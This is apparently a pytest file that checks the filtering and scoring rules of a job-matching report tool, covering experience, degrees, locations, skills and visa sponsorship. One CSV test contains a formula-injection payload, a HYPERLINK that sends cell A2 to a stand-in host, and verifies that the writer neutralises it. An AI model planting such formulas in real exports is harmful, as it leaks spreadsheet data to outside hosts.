"""Filtering and scoring rules in sponsor_daily_report.py.

Each test pins one rule. Most of them guard against over-filtering, since a
rule that is slightly too broad removes jobs a candidate should have seen and
leaves no trace in the output.
"""

import pytest

import sponsor_daily_report as sdr
import sponsorscan as ss


# ------------------------------------------------- experience requirements

@pytest.mark.parametrize("text", [
    "Our 401(k) vests after 3 years of service.",
    "The company was founded 10 years ago.",
    "Unlimited PTO, and a sabbatical every 5 years.",
    "We have been profitable for 8 years running.",
])
def test_years_without_experience_is_not_a_requirement(text):
    """A duration on its own is not an experience requirement.

    Benefits and company history routinely quote a number of years, and
    reading those as requirements removes entry-level postings.
    """
    assert list(sdr.iter_experience_requirements(text)) == []


@pytest.mark.parametrize("text,expected", [
    ("5+ years of experience", (5, None)),
    ("1-2 years of relevant professional experience", (1, 2)),
    ("2+ years of production experience developing services", (2, None)),
    ("3 years' software engineering experience", (3, None)),
    ("Minimum 7 years of industry experience required", (7, None)),
    ("Experience: 4+ years", (4, None)),
])
def test_real_experience_requirements_are_detected(text, expected):
    assert list(sdr.iter_experience_requirements(text))[0] == expected


def test_new_grad_posting_survives_benefit_boilerplate():
    description = (
        "We are hiring new graduates. Our 401(k) vests after 3 years of "
        "service and the company was founded 10 years ago."
    )
    bonus, reason, signals, years = sdr.career_level_score(
        "Software Engineer, New Grad", description, {})
    assert reason is None
    assert bonus is not None
    assert "new grad" in signals
    assert years is None


def test_experience_over_limit_still_rejects():
    bonus, reason, _, years = sdr.career_level_score(
        "Software Engineer", "We need 6+ years of experience.", {})
    assert bonus is None
    assert reason == "6+ years required"
    assert years == 6


# ---------------------------------------------------------- degree filters

def test_degree_required_is_rejected_by_default():
    _, reason, _, _ = sdr.career_level_score(
        "Research Engineer", "A PhD in computer science is required.", {})
    assert reason == "PhD required in description"


def test_degree_as_a_bonus_is_kept_by_default():
    """"A Master's is a plus" is not a requirement and must not disqualify."""
    bonus, reason, _, _ = sdr.career_level_score(
        "Software Engineer", "A Master's degree is a plus. New grads welcome.", {})
    assert reason is None
    assert bonus is not None


def test_mentions_flag_is_stricter_than_required_flag():
    profile = {"reject_masters_mentions": True}
    _, reason, _, _ = sdr.career_level_score(
        "Software Engineer", "A Master's degree is a plus.", profile)
    assert reason == "Master's mentioned in description"


def test_degree_required_flag_can_be_disabled():
    profile = {"reject_phd_required": False}
    bonus, reason, _, _ = sdr.career_level_score(
        "Research Engineer", "A PhD is required.", profile)
    assert reason is None
    assert bonus is not None


def test_a_job_described_as_a_postdoc_is_rejected_by_default():
    _, reason, _, _ = sdr.career_level_score(
        "Research Engineer", "This is a postdoctoral appointment.", {})
    assert reason == "postdoctoral role"


def test_faculty_and_postdocs_as_colleagues_do_not_reject():
    # University postings name the people a role works with. Treating that as
    # the role itself dropped 21 of 22 such research postings in a 30-day sample.
    bonus, reason, _, _ = sdr.career_level_score(
        "Research Software Engineer",
        "You will work closely with faculty, postdocs and graduate students.", {})
    assert reason is None
    assert bonus is not None


def test_a_faculty_title_is_rejected_even_with_phd_roles():
    _, reason, _, _ = sdr.career_level_score(
        "Assistant Professor of Computer Science", "", {"include_phd_roles": True})
    assert reason == "faculty title"


@pytest.mark.parametrize("title, description", [
    ("Postdoctoral Research Associate", ""),
    ("PhD Research Scientist", ""),
    ("Research Engineer", "This is a postdoctoral appointment."),
    ("Research Scientist", "A PhD in physics is required."),
])
def test_phd_level_roles_are_kept_only_with_phd_roles(title, description):
    _, default_reason, _, _ = sdr.career_level_score(title, description, {})
    bonus, reason, _, _ = sdr.career_level_score(
        title, description, {"include_phd_roles": True})
    assert default_reason is not None
    assert reason is None
    assert bonus is not None


# ------------------------------------------------------- research families

RESEARCH_ROLES = ["Postdoctoral Researcher", "Research Software Engineer",
                  "Research Programmer", "Computational Scientist", "Bioinformatics",
                  "Research Associate", "Data Analyst"]


@pytest.mark.parametrize("title, family", [
    ("Research Software Engineer", "Research Software Engineer"),
    ("Scientific Software Developer", "Research Software Engineer"),
    ("Research Programmer, Genomics", "Research Programmer"),
    ("Scientific Programmer", "Research Programmer"),
    ("Computational Biologist", "Computational Scientist"),
    ("Computational Scientist, Climate", "Computational Scientist"),
    ("Bioinformatics Scientist", "Bioinformatics"),
    ("Bioinformatician", "Bioinformatics"),
    ("Research Associate, Machine Learning", "Research Associate"),
    ("Research Specialist", "Research Associate"),
    ("Data Analyst", "Data Analyst"),
    ("Postdoctoral Fellow in AI", "Postdoctoral Researcher"),
    ("Postdoc, Robotics", "Postdoctoral Researcher"),
])
def test_research_families_match_their_titles(title, family):
    roles = sdr.build_target_roles({"target_roles": RESEARCH_ROLES})
    assert sdr.classify_role(title, roles)[0] == family


@pytest.mark.parametrize("title", ["Data Analyst", "Research Associate",
                                   "Bioinformatics Scientist"])
def test_a_profile_without_roles_does_not_take_research_titles(title):
    # The built-in set, used when a profile names no roles, stays as it was, so
    # nobody's matches change until they ask for research roles.
    assert sdr.classify_role(title, sdr.build_target_roles({}))[0] is None


# ----------------------------------------------------------- US locations

@pytest.mark.parametrize("location", [
    "San Francisco, CA",
    "Austin, TX 78701",
    "New York",
    "Remote - US",
    "Seattle, Washington",
    "United States",
    "CA",
    "Indianapolis, Indiana",  # "india" must not read as a foreign country
    "Indiana - Indianapolis; Texas - Austin",
])
def test_us_locations(location):
    assert sdr.is_us_location(location) is True


@pytest.mark.parametrize("location", [
    "Remote in Europe",   # the word "in" must not read as Indiana
    "Remote or Oregon-adjacent, EMEA",
    "London, UK",
    "Bengaluru, India",
    "Toronto, Canada",
    "Berlin",
    "",
])
def test_non_us_locations(location):
    assert sdr.is_us_location(location) is False


@pytest.mark.parametrize("location, verdict", [
    ("New York or London", "us"),        # a US option among several
    ("Bangalore, India; Austin, TX", "us"),
    ("Paris, TX", "us"),
    ("San Francisco", "us"),             # a well-known US city, even without a state
    ("Seattle", "us"),
    ("Springfield", "unclear"),          # a city name the list does not know
    ("Remote", "unclear"),
    ("Hybrid", "unclear"),
    ("2 Locations", "unclear"),
    ("", "unclear"),
    ("Toronto", "non_us"),
    ("London, UK", "non_us"),
    ("Remote - Canada", "non_us"),
    ("Remote or Oregon-adjacent, EMEA", "non_us"),
])
def test_location_verdict(location, verdict):
    assert sdr.location_verdict(location) == verdict


# Postings that reached a user's matches from these boards, before the list of
# countries and cities was complete.
@pytest.mark.parametrize("location", [
    "Bratislava, Slovakia, Slovakia",
    "São Paulo",
    "Sao Paulo, Brazil",
    "Bangalore",
    "Bengaluru, Karnataka",
    "Hyderabad",
    "Kraków, Poland",
    "Remote - Czechia",
    "Mexico City",
    "Tel Aviv-Yafo",
    "Remote, LATAM",
    "Ho Chi Minh City",
])
def test_foreign_cities_and_countries_are_not_us(location):
    assert sdr.location_verdict(location) == "non_us"


# Postings that read as US: "usa" inside "Jerusalem" and "Busan", and a
# building named Phoenix in Hyderabad.
@pytest.mark.parametrize("location", [
    "Israel, Jerusalem, Israel",
    "Jerusalem",
    "South Korea - Busan",
    "Hyderabad - Phoenix Aquila, India, India",
    "Hyderabad - Phoenix Aquila, India; Bengaluru, India, India",
])
def test_us_words_inside_foreign_places_are_not_us(location):
    assert sdr.location_verdict(location) == "non_us"


# A US city listed beside places abroad is still a US option.
@pytest.mark.parametrize("location", [
    "Phoenix or Hyderabad, India",
    "Seattle, Toronto",
    "Toronto Canada, San Francisco, Remote in US, Remote in Canada",
    "New York City, Toronto, Chicago, EMEA, or Remote",
    "Remote, USA",
    "U.S. Remote",
])
def test_us_options_next_to_foreign_ones_stay_us(location):
    assert sdr.location_verdict(location) == "us"


@pytest.mark.parametrize("location", [
    "Vienna, VA",              # a US city named after a foreign one
    "Athens, GA",
    "Albuquerque, New Mexico",  # "Mexico" inside a state name
    "Georgia",                 # the state, not the country
    "Lebanon, NH",
])
def test_us_places_with_foreign_names_stay_us(location):
    assert sdr.location_verdict(location) == "us"


# Boards that write a country's two-letter code beside the city, where the code
# is also a state's: India's IN is Indiana's, Canada's CA is California's. Each
# reached a feed as a US job.
@pytest.mark.parametrize("location", [
    "IN - Bangalore",
    "Bangalore - IN",
    "Pune, IN",
    "CA - Toronto",
    "Toronto, ON, CA",
    "DE - Berlin",
    "Munich, DE",
    "IL - Tel Aviv",
    "ID - Jakarta",
    "Bangalore, IN; Pune, IN",
])
def test_country_codes_shared_with_states_are_read_by_their_city(location):
    assert sdr.location_verdict(location) == "non_us"


# The same codes beside a city outside that country are still the state, even
# a city abroad that is not in it (Dublin, Delhi) or one listed in another place
# of the same posting (Toronto).
@pytest.mark.parametrize("location", [
    "Los Angeles, CA",
    "Dublin, CA",
    "Delhi, CA",
    "CA - San Francisco",
    "New Lebanon, IN",
    "Indianapolis, IN",
    "Berlin, MD",
    "Dublin, CA; San Francisco, CA",
    "Toronto, ON; Pleasanton, CA",
    "Vancouver, BC / Fresno, CA",
    "Pune, IN; Carmel, IN",
])
def test_shared_codes_beside_other_cities_stay_states(location):
    assert sdr.location_verdict(location) == "us"


def test_shared_code_cities_are_all_foreign_cities():
    # A city added to one list and not the other would match one way only.
    for code, cities in sdr.SHARED_CODE_CITIES.items():
        assert code in sdr.US_STATE_CODES
        assert cities <= sdr.NON_US_CITIES, cities - sdr.NON_US_CITIES


# ------------------------------------------------------------ company tier

@pytest.mark.parametrize("company", ["Fig Inc", "Red", "Scal", "Open"])
def test_partial_names_do_not_inherit_a_tier(company):
    """A short name that is a substring of a tier entry must not inherit it."""
    assert sdr.company_tier(company) == sdr.DEFAULT_TIER


@pytest.mark.parametrize("company,tier", [
    ("Nvidia Corporation", 5),
    ("OpenAI", 5),
    ("Reddit, Inc.", 4),
    ("Netflix", 3),
    ("Some Unlisted Startup LLC", sdr.DEFAULT_TIER),
])
def test_full_names_get_their_tier(company, tier):
    assert sdr.company_tier(company) == tier


def test_profile_company_tiers_replace_the_defaults():
    tiers = sdr.build_company_tiers({"company_tiers": {"5": ["Acme Robotics"], "4": []}})
    assert sdr.company_tier("Acme Robotics Inc", tiers) == 5
    # Once a profile supplies its own table, the built-in entries do not apply.
    assert sdr.company_tier("OpenAI", tiers) == sdr.DEFAULT_TIER


def test_empty_profile_tiers_fall_back_to_defaults():
    tiers = sdr.build_company_tiers({"company_tiers": {"5": [], "4": [], "3": []}})
    assert tiers == sdr.DEFAULT_COMPANY_TIERS


# ------------------------------------------------------------- preferences

def test_preferred_company_and_location_matching():
    assert sdr.matches_preferred_company("Stripe, Inc.", ["Stripe"]) is True
    assert sdr.matches_preferred_company("Striped Socks Co", ["Stripe"]) is False
    assert sdr.matches_preferred_location("Remote, California", ["california"]) is True
    assert sdr.matches_preferred_location("Austin, TX", ["california"]) is False


@pytest.mark.parametrize("country", ["US", "USA", "U.S.A.", "United States",
                                     "united states of america", "America"])
def test_a_country_name_boosts_no_posting(country):
    # Every match is in the US already; "US" must not match inside "Austin".
    for location in ("Austin, TX", "Remote, USA", "New York, NY, United States"):
        assert sdr.matches_preferred_location(location, [country]) is False
    assert sdr.matches_preferred_location("Austin, TX", [country, "Austin"]) is True


@pytest.mark.parametrize("title", ["Forward Deployed Engineer", "Forward-Deployed Software Engineer",
                                   "Forward Deployed AI Engineer, New Grad"])
def test_forward_deployed_titles_are_their_own_role(title):
    assert sdr.classify_role(title)[0] == "Forward Deployed Engineer"


# ------------------------------------------------------- work authorization

def test_authorization_flags_gate_their_own_patterns():
    clearance = "An active security clearance is required."
    assert sdr.violates_work_authorization(clearance, {"reject_clearance_roles": True})
    assert not sdr.violates_work_authorization(
        clearance, {"reject_clearance_roles": False,
                    "reject_opt_excluded": False,
                    "reject_citizenship_required": False,
                    "reject_permanent_authorization_required": False})


def test_citizen_only_posting_blocked_for_opt_profile():
    blob = "Applicants must be a US citizen."
    assert sdr.violates_work_authorization(blob, {"reject_citizenship_required": True})


def test_generic_no_sponsorship_is_not_disqualifying_for_opt():
    """An OPT candidate may already hold authorization, so this is not a block."""
    blob = "We do not offer visa sponsorship for this role."
    assert not sdr.violates_work_authorization(blob, {})


def test_now_or_in_the_future_is_disqualifying():
    blob = ("Candidates requiring sponsorship now or in the future "
            "will not be considered.")
    assert sdr.violates_work_authorization(blob, None)


@pytest.mark.parametrize("blob", [
    "We are unable to sponsor now or in the future.",
    "We will not sponsor employment visas now or in the future.",
    "Candidates requiring sponsorship now or in the future will not be considered.",
])
def test_refusing_future_sponsorship_blocks_an_opt_profile(blob):
    # OPT ends; a posting that will never sponsor is a dead end, and its
    # "now or in the future" question gets an automatic no.
    assert sdr.violates_work_authorization(blob, {"work_authorization": "opt"})


def test_future_sponsorship_refusal_can_be_kept_by_choice():
    blob = "We are unable to sponsor now or in the future."
    assert not sdr.violates_work_authorization(
        blob, {"work_authorization": "opt", "reject_no_future_sponsorship": False})


def test_future_sponsorship_refusal_never_blocks_a_citizen():
    blob = "We are unable to sponsor now or in the future."
    assert not sdr.violates_work_authorization(
        blob, {"work_authorization": "us_citizen", "reject_no_future_sponsorship": True})


def test_authorization_warnings_flag_contradictions():
    warnings = sdr.authorization_warnings({
        "work_authorization": "us_citizen",
        "reject_citizenship_required": True,
        "reject_permanent_authorization_required": True,
    })
    assert len(warnings) == 2
    assert all("us_citizen" in w for w in warnings)


def test_coherent_profile_produces_no_warnings():
    assert sdr.authorization_warnings({
        "work_authorization": "us_citizen",
        "reject_citizenship_required": False,
        "reject_permanent_authorization_required": False,
    }) == []


# ------------------------------------------------------------ roles/skills

def test_role_aliases_resolve_to_the_shared_definition():
    """A profile saying "AI Engineer" must get the AI/ML patterns and score."""
    roles = sdr.build_target_roles({"target_roles": ["AI Engineer"]})
    name, patterns, score = roles[0]
    assert name == "AI Engineer"
    assert score == 64
    assert any(p.search("Senior AI Engineer") for p in patterns)


def test_unknown_role_falls_back_to_a_literal_match():
    roles = sdr.build_target_roles({"target_roles": ["Quantum Wrangler"]})
    family, base = sdr.classify_role("Quantum Wrangler II", roles)
    assert family == "Quantum Wrangler"
    assert base == sdr.DEFAULT_ROLE_SCORE


def test_default_roles_used_when_profile_lists_none():
    assert sdr.build_target_roles({}) is sdr.TARGET_ROLES
    assert sdr.classify_role("Software Engineer") == ("Software Engineer", 47)


def test_profile_skills_use_the_shared_pattern_table():
    skills = sdr.build_resume_skills({"skills": {"GCP": 5}})
    matched, points = sdr.score_skills("Engineer", "Experience with Google Cloud", skills)
    assert matched == ["GCP"]
    assert points == 5


def test_skill_points_are_capped():
    _, points = sdr.score_skills(
        "Engineer", " ".join(sdr.SKILL_PATTERNS) + " python pytorch tensorflow sql")
    assert points == sdr.MAX_SKILL_POINTS


# ----------------------------------------------------------- posting dates

@pytest.mark.parametrize("value", [None, "", "not a date", "tomorrow"])
def test_unparseable_dates_return_none(value):
    assert sdr.parse_posted_datetime(value) is None


def test_date_only_values_use_end_of_day():
    parsed = sdr.parse_posted_datetime("2026-07-25")
    assert (parsed.hour, parsed.minute) == (23, 59)


def test_millisecond_and_second_timestamps_agree():
    assert (sdr.parse_posted_datetime("1750000000")
            == sdr.parse_posted_datetime("1750000000000"))


def test_naive_iso_is_treated_as_utc():
    assert sdr.parse_posted_datetime("2026-07-25T12:00:00").tzinfo is not None


# --------------------------------------------------------------- job keys

def test_tracking_parameters_do_not_create_a_new_job():
    a = sdr.stable_job_key("Acme", "Engineer", "SF", "https://Acme.com/jobs/1?utm_source=x")
    b = sdr.stable_job_key("Acme", "Engineer", "SF", "https://acme.com/jobs/1/")
    assert a == b


def test_key_falls_back_to_company_and_title_without_a_url():
    key = sdr.stable_job_key("Acme, Inc.", "Software  Engineer", "SF", "")
    assert key == "acme|software engineer|sf"


# -------------------------------------------------------------- priorities

@pytest.mark.parametrize("score,fit,expected", [
    (160, 80, "P1 - Apply ASAP"),
    (140, 70, "P2 - Strong Apply"),
    (120, 50, "P3 - Apply"),
    (100, 50, "P4 - Review"),
])
def test_priority_labels(score, fit, expected):
    assert sdr.priority_label(score, fit) == expected


# -------------------------------------------------- extended skill vocabulary
#
# The original table was Python/ML oriented, so a backend or data candidate
# fell back to literal matching for most of their stack. Each case below is a
# phrase a real posting would use.

NEW_SKILL_CASES = [
    ("PostgreSQL", "Experience with PostgreSQL and Redis"),
    ("PostgreSQL", "We run Postgres in production"),
    ("MongoDB", "Familiarity with MongoDB"),
    ("MongoDB", "Data stored in Mongo"),
    ("Redis", "Caching with Redis"),
    ("Kubernetes", "Deploy to Kubernetes"),
    ("Kubernetes", "Experience with K8s"),
    ("Terraform", "Infrastructure as code using Terraform"),
    ("Linux", "Comfortable on Linux"),
    ("CI/CD", "Build and maintain CI/CD pipelines"),
    ("CI/CD", "Experience with continuous integration"),
    ("Rust", "Systems programming in Rust"),
    ("C#", "Backend services in C#"),
    (".NET", "Building on .NET"),
    ("Ruby", "Our API is written in Ruby"),
    ("PHP", "Legacy PHP services"),
    ("Kotlin", "Android development with Kotlin"),
    ("Swift", "iOS development in Swift"),
    ("Scala", "Data pipelines in Scala"),
    ("Spark", "Large scale processing with Apache Spark"),
    ("Spark", "Experience with PySpark"),
    ("Kafka", "Event streaming via Kafka"),
    ("Airflow", "Orchestration with Airflow"),
    ("Snowflake", "Warehouse on Snowflake"),
    ("Databricks", "We use Databricks"),
    ("Tableau", "Dashboards in Tableau"),
    ("Power BI", "Reporting with Power BI"),
    ("Angular", "Frontend in Angular"),
    ("Vue", "Components written in Vue.js"),
    ("Next.js", "Built with Next.js"),
    ("Django", "Python web services using Django"),
    ("Spring", "Java services on Spring Boot"),
    ("GraphQL", "Our API uses GraphQL"),
    ("REST APIs", "Design and build REST APIs"),
    ("HTML/CSS", "Strong HTML and CSS fundamentals"),
    ("MATLAB", "Simulation in MATLAB"),
    ("Bash/Shell", "Comfortable writing bash scripts"),
    ("Agile/Scrum", "We work in two week Scrum sprints"),
    ("Selenium", "Automated browser tests with Selenium"),
    ("Go", "Experience with Go, Python, and Rust"),
    ("Go", "Backend written in Golang"),
]


@pytest.mark.parametrize("skill,posting", NEW_SKILL_CASES)
def test_extended_vocabulary_matches_real_phrasing(skill, posting):
    assert skill in sdr.SKILL_PATTERNS, f"{skill} missing from SKILL_PATTERNS"
    compiled = sdr.build_resume_skills({"skills": {skill: 5}})
    matched, _ = sdr.score_skills("Engineer", posting, compiled)
    assert matched == [skill], f"{skill!r} did not match {posting!r}"


# Names that are ordinary English words need to stay narrow, or they match
# prose in every posting and flatten the ranking.

FALSE_POSITIVE_CASES = [
    ("Go", "We want someone who can go fast and ship features"),
    ("Spring", "Summer and Spring 2027 internships are open"),
    ("Excel", "Candidates who excel at communication"),
    ("Excel", "You will excel in a fast paced team"),
]


@pytest.mark.parametrize("skill,posting", FALSE_POSITIVE_CASES)
def test_ambiguous_names_do_not_match_ordinary_prose(skill, posting):
    compiled = sdr.build_resume_skills({"skills": {skill: 5}})
    matched, _ = sdr.score_skills("Engineer", posting, compiled)
    assert matched == [], f"{skill!r} wrongly matched {posting!r}"


def test_excel_still_matches_the_actual_tool():
    compiled = sdr.build_resume_skills({"skills": {"Excel": 5}})
    matched, _ = sdr.score_skills("Analyst", "Advanced Microsoft Excel required", compiled)
    assert matched == ["Excel"]


# ------------------------------------------------------ senior vs early career

@pytest.mark.parametrize("title", [
    "Technical Program Manager Intern",
    "Team Lead Intern, Summer 2027",
    "Product Manager, New Grad",
    "Solutions Architect - Early Career",
    "Entry-Level Engineering Manager Apprentice",
])
def test_early_career_wording_beats_a_senior_word(title):
    score, reason, _, _ = sdr.career_level_score(title, "")
    assert score is not None, reason


@pytest.mark.parametrize("title", [
    "Senior Software Engineer",
    "Senior Associate, Data",
    "Lead Data Scientist",
    "Staff Engineer, Junior Mentorship Program",
])
def test_senior_titles_stay_rejected(title):
    score, reason, _, _ = sdr.career_level_score(title, "")
    assert score is None and reason == "senior-level title"



# ------------------------------------------------ sponsorship for citizens

HEAVY_FILER = {"certified": 500, "display": "Big Co", "senior_share": 0.6,
               "titles": ["software engineer"], "trouble_rate": 0.0}
CITIZEN = {"work_authorization": "us_citizen"}


def test_citizen_scores_the_same_with_or_without_filing_history():
    blob = "Visa sponsorship is available."
    heavy = sdr.sponsorship_score(HEAVY_FILER, "Software Engineer", blob, profile=CITIZEN)
    none = sdr.sponsorship_score(None, "Software Engineer", "", profile=CITIZEN)
    assert heavy[0] == none[0] == sdr.CITIZEN_SPONSORSHIP_POINTS


def test_opt_candidate_still_scores_filing_history():
    opt = {"work_authorization": "opt"}
    heavy, _ = sdr.sponsorship_score(HEAVY_FILER, "Software Engineer", "", profile=opt)
    none, _ = sdr.sponsorship_score(None, "Software Engineer", "", profile=opt)
    assert heavy > none == 0


# ------------------------------------------------- false drops (career level)
#
# Each "keep" case was dropped by the filters before; each "drop" case is a
# real requirement that must keep dropping.

@pytest.mark.parametrize("description", [
    "3+ years of experience with SQL preferred.",
    "Preferred qualifications:\n3+ years of experience building APIs.",
    "Bachelor's degree or 4 years of equivalent experience.",
    "Our team brings 20 years of experience serving clients.",
    "We have 15+ years of experience in fintech.",
    "BS with 2+ years of experience, or MS with 0 years of experience.",
    "Required skills: proficiency with MS Excel and MS SQL Server.",
    "Must have strong communication skills and familiarity with MS Office.",
    "Required: Bachelor's or Master's degree in Computer Science.",
    "Master's degree or equivalent practical experience required.",
])
def test_not_a_requirement_is_kept(description):
    bonus, reason, _, _ = sdr.career_level_score("Software Engineer", description, {})
    assert bonus is not None, reason


@pytest.mark.parametrize("description, reason", [
    ("Five (5) years of professional experience required.", "5+ years required"),
    ("Three years of experience required.", "3+ years required"),
    ("5+ years of experience required; 7+ years preferred.", "5+ years required"),
    ("You have 3+ years of experience with distributed systems.", "3+ years required"),
    ("We are looking for someone with 3+ years of experience.", "3+ years required"),
    ("Master's degree in Computer Science required.", "Master's required in description"),
    ("PhD or Master's degree required.", "Master's required in description"),
    ("Minimum qualifications: PhD in machine learning.", "PhD required in description"),
])
def test_real_requirement_still_drops(description, reason):
    assert sdr.career_level_score("Software Engineer", description, {})[1] == reason


# ------------------------------------------ false drops (work authorization)

OPT_RULES = {"work_authorization": "opt"}


@pytest.mark.parametrize("blob", [
    "This position does not require a security clearance.",
    "No security clearance is needed for this role.",
    "A security clearance is not required.",
    "This role may be subject to U.S. export control laws; we sponsor visas.",
    "Our products are subject to export controls.",
])
def test_negated_or_boilerplate_restriction_is_kept(blob):
    assert not sdr.violates_work_authorization(blob, OPT_RULES)
    assert not sdr.violates_work_authorization(blob, None)
    assert not any(p.search(blob) for p in ss.DISQ_RE)


@pytest.mark.parametrize("blob", [
    "Must be able to obtain and maintain a security clearance.",
    "An active security clearance is required.",
    "This role requires access to export-controlled technology.",
    "This program is ITAR-regulated.",
    "Only U.S. citizens are eligible for this role.",
])
def test_real_restriction_still_drops(blob):
    assert sdr.violates_work_authorization(blob, OPT_RULES)
    assert sdr.violates_work_authorization(blob, None)
    assert any(p.search(blob) for p in ss.DISQ_RE)


def test_withdrawn_or_denied_filings_do_not_lower_the_score():
    # A withdrawal is usually the candidate taking another offer or the role
    # closing, and "certified - withdrawn" is routine at large sponsors. Neither
    # says the employer will not sponsor.
    opt = {"work_authorization": "opt"}
    clean = sdr.sponsorship_score(HEAVY_FILER, "Software Engineer", "", profile=opt)
    churn = sdr.sponsorship_score(dict(HEAVY_FILER, trouble_rate=0.6),
                                  "Software Engineer", "", profile=opt)
    assert churn == clean


# ------------------------------------------------------ employer signals

def test_signals_name_years_client_sites_and_new_hires():
    emp = dict(HEAVY_FILER, filed=100, secondary=60, new_hires=25,
               first_fy=2024, last_fy=2026)
    signals = sdr.employer_signals(emp, current_fy=2026)
    assert signals["lca_years"] == "FY2024-FY2026"
    assert signals["lca_client_site_share"] == 0.6
    assert signals["lca_new_hire_share"] == 0.25
    assert "most filings place workers at client sites (60%)" in signals["notes"]


def test_a_sponsor_that_stopped_filing_is_flagged():
    emp = dict(HEAVY_FILER, filed=10, secondary=0, new_hires=5,
               first_fy=2023, last_fy=2024)
    assert "no filings since FY2024" in sdr.employer_signals(emp, current_fy=2026)["notes"]


def test_signals_are_blank_without_an_employer():
    signals = sdr.employer_signals(None, current_fy=2026)
    assert signals == {"lca_years": "", "lca_client_site_share": "",
                       "lca_new_hire_share": "", "perm_certified": "",
                       "notes": []}


def test_green_card_filings_are_noted():
    emp = dict(HEAVY_FILER, filed=100, secondary=0, new_hires=20, first_fy=2026,
               last_fy=2026, perm_certified=12)
    signals = sdr.employer_signals(emp, current_fy=2026)
    assert signals["perm_certified"] == 12
    assert "sponsors green cards (12 PERM certified)" in signals["notes"]


# Bare US cities, as boards list them. The location caution would otherwise
# land on most rows.
@pytest.mark.parametrize("location", [
    "San Francisco", "New York City", "NYC", "Seattle Office", "Hybrid - San Francisco",
    "Mountain View", "Redmond", "Austin", "Bay Area", "New York City or London",
])
def test_known_us_cities_without_a_state_are_us(location):
    assert sdr.location_verdict(location) == "us"


@pytest.mark.parametrize("location", ["Durham, England", "Cambridge, UK", "Richmond, British Columbia",
                                      "In-Office", "Remote"])
def test_shared_or_missing_city_names_are_not_assumed_us(location):
    assert sdr.location_verdict(location) != "us"


def test_every_authorization_pattern_has_its_gate_words():
    # A pattern added without gate words would be skipped by zip(), silently.
    for flag, patterns in sdr.AUTHORIZATION_CHECKS.items():
        assert len(sdr.AUTHORIZATION_GATES[flag]) == len(patterns), flag
        assert all(words for words in sdr.AUTHORIZATION_GATES[flag]), flag


def test_report_csv_writes_formula_cells_as_text(tmp_path):
    # Board text such as a title starting with "=" must open as text, not run
    # as a formula, in whatever spreadsheet the CSV is opened with.
    import csv
    path = tmp_path / "matches.csv"
    sdr.write_csv(path, [{"title": '=HYPERLINK("https://x.example/?"&A2,"Apply")',
                          "company": "@Acme", "location": "-Remote", "score": 97}],
                  ["title", "company", "location", "score"])
    with open(path, encoding="utf-8-sig", newline="") as fh:
        (row,) = list(csv.DictReader(fh))
    assert row == {"title": '\'=HYPERLINK("https://x.example/?"&A2,"Apply")',
                   "company": "'@Acme", "location": "'-Remote", "score": "97"}


def test_cpp_and_skill_patterns_match_accurately():
    compiled = sdr.build_resume_skills({"skills": {
        "C++": 5, ".NET": 4, "Go": 4, "Excel": 3,
        "Research/Publications": 3, "APIs/Cloud": 3, "Machine Learning": 5,
    }})
    matched, _ = sdr.score_skills(
        "Systems Engineer",
        "Build services in C++, Python, and Go. Strong REST APIs and publications.",
        compiled,
    )
    assert set(matched) == {"C++", "Go", "Research/Publications", "APIs/Cloud"}

    false_pos, _ = sdr.score_skills(
        "Lab Technician",
        "Email jobs@example.net. Mix 10 ml buffer. Succeed in go-to-market and excel under pressure.",
        compiled,
    )
    assert false_pos == []


def test_decimal_yoe_or_more_and_degree_alternatives():
    assert list(sdr.iter_experience_requirements("0.5 years of experience in Python")) == [(0, None)]
    assert list(sdr.iter_experience_requirements("1.5 years of experience building APIs")) == [(1, None)]
    assert list(sdr.iter_experience_requirements("3 or more years of experience")) == [(3, None)]
    assert list(sdr.iter_experience_requirements("five or more years of experience")) == [(5, None)]
    assert list(sdr.iter_experience_requirements(
        "5+ years of hands-on, production software engineering experience"
    )) == [(5, None)]
    assert list(sdr.iter_experience_requirements(
        "B.S. Computer Science with 5+ years of experience, or M.S. Computer Science with 0 years of experience"
    )) == [(0, None)]


def test_degree_checks_avoid_ms_false_positives_and_respect_oxford_commas():
    assert sdr.MASTERS_REQUIRED_RE.search("Must achieve sub-10 ms latency") is None
    assert sdr.MASTERS_REQUIRED_RE.search("Must be located in Jackson, MS") is None
    assert sdr.PHD_REQUIRED_RE.search("BS, MS, or PhD degree required in Computer Science.") is None
    assert sdr.MASTERS_REQUIRED_RE.search("BS, MS, or PhD degree required in Computer Science.") is None
    assert sdr.PHD_REQUIRED_RE.search("Bachelor's, Master's, or PhD required.") is None
    assert sdr.MASTERS_REQUIRED_RE.search("Requires a Master's in Computer Science.") is not None

    bonus, reason, _, _ = sdr.career_level_score(
        "Research Scientist",
        "Master's degree required in Computer Science.",
        {"include_phd_roles": True, "reject_masters_required": True},
    )
    assert reason is None and bonus is not None


@pytest.mark.parametrize("location, expected", [
    ("San Jose, Costa Rica", "non_us"),
    ("Burlington, Ontario, Canada", "non_us"),
    ("Hyderabad, Phoenix Aquila", "non_us"),
    ("Perth, WA, Australia", "non_us"),
    ("Waterloo, ON, CA", "non_us"),
    ("India - IN", "non_us"),
    ("Milan, MI, Italy", "non_us"),
    ("Ra'anana, IL", "non_us"),
    ("Tbilisi, Georgia", "non_us"),
    ("Remote - North America (Canada)", "non_us"),
    ("Cambridge, U.K.", "non_us"),
    ("Remote, U.K.", "non_us"),
    ("San Francisco - London", "us"),
    ("Washington D.C. Office", "us"),
])
def test_location_verdict_edge_cases(location, expected):
    assert sdr.location_verdict(location) == expected


def test_preferred_location_uses_word_boundaries():
    assert sdr.matches_preferred_location("Chicago, IL", ["CA"]) is False
    assert sdr.matches_preferred_location("Austin, TX", ["IN"]) is False
    assert sdr.matches_preferred_location("Sunnyvale, CA", ["NY"]) is False
    assert sdr.matches_preferred_location("San Francisco, CA", ["CA"]) is True


def test_opt_profile_catches_without_sponsorship_phrasings():
    profile = {"work_authorization": "opt", "reject_no_future_sponsorship": True}
    assert sdr.authorization_conflict(
        "Must be authorized to work in the US without current or future sponsorship.", profile
    ) is not None
    assert sdr.authorization_conflict(
        "Must be legally authorized to work in the U.S. without visa sponsorship now or in the future.",
        profile,
    ) is not None


def test_corrupt_state_file_warns_and_does_not_crash(tmp_path, capsys):
    bad = tmp_path / "state.json"
    bad.write_text("[1, 2, 3]", encoding="utf-8")
    assert sdr.load_previous_state(bad) == ({}, None, False)
    assert "malformed" in capsys.readouterr().err
